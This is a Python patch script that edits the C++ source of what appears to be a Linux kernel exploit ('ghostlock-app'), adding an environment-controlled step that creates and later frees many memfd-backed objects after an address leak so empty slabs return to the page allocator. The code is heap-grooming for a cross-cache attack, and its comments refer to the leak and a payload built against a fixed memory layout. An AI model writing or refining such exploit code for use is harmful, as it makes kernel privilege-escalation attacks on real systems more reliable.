"""GLK_EXTRA_SLABS: create extra mm holders *after* the leak and release them
together with the others, so many more empty slabs exist at discard time without
shifting the layout that the leak and the payload were computed against."""
import io

P = r"ghostlock-app\src\core\support\util.cpp"
s = io.open(P, encoding="utf-8").read()

# allocate after the payload is built
OLD = """        SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, reclaim_sv.data()));"""
NEW = """        /* Extra mm holders created *after* the leak: they consume fresh slabs, so
         * they cannot shift the block the leak reported, but releasing them
         * together with the rest pushes the cache past min_partial and forces
         * the empty slabs back to the buddy allocator. */
        std::vector<int32_t> extra_memfds;
        if (const char *extra_env = std::getenv("GLK_EXTRA_SLABS");
            extra_env != nullptr && *extra_env != '\\0') {
            const size_t extra_slabs =
                    static_cast<size_t>(std::strtoul(extra_env, nullptr, 10));
            extra_memfds.reserve(extra_slabs * mm_objs_per_slab);
            for (size_t i = 0; i < extra_slabs * mm_objs_per_slab; i++) {
                const int32_t fd = clone_memfd();
                if (fd < 0) break;
                extra_memfds.push_back(fd);
            }
            pr_info("extra slabs: %zu holders created\\n", extra_memfds.size());
        }
        SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, reclaim_sv.data()));"""
assert OLD in s, "socketpair anchor missing"
s = s.replace(OLD, NEW, 1)

# release them with everything else, before the leak memfd
OLD2 = """        if (std::getenv("GLK_FREE_ALL") != nullptr) {"""
NEW2 = """        for (size_t i = 0; i < extra_memfds.size(); i++) {
            if (extra_memfds[i] >= 0) {
                (void) close(extra_memfds[i]);
                extra_memfds[i] = -1;
            }
        }
        if (std::getenv("GLK_FREE_ALL") != nullptr) {"""
assert OLD2 in s, "free-all anchor missing"
s = s.replace(OLD2, NEW2, 1)

io.open(P, "w", encoding="utf-8", newline="\n").write(s)
print("patched")
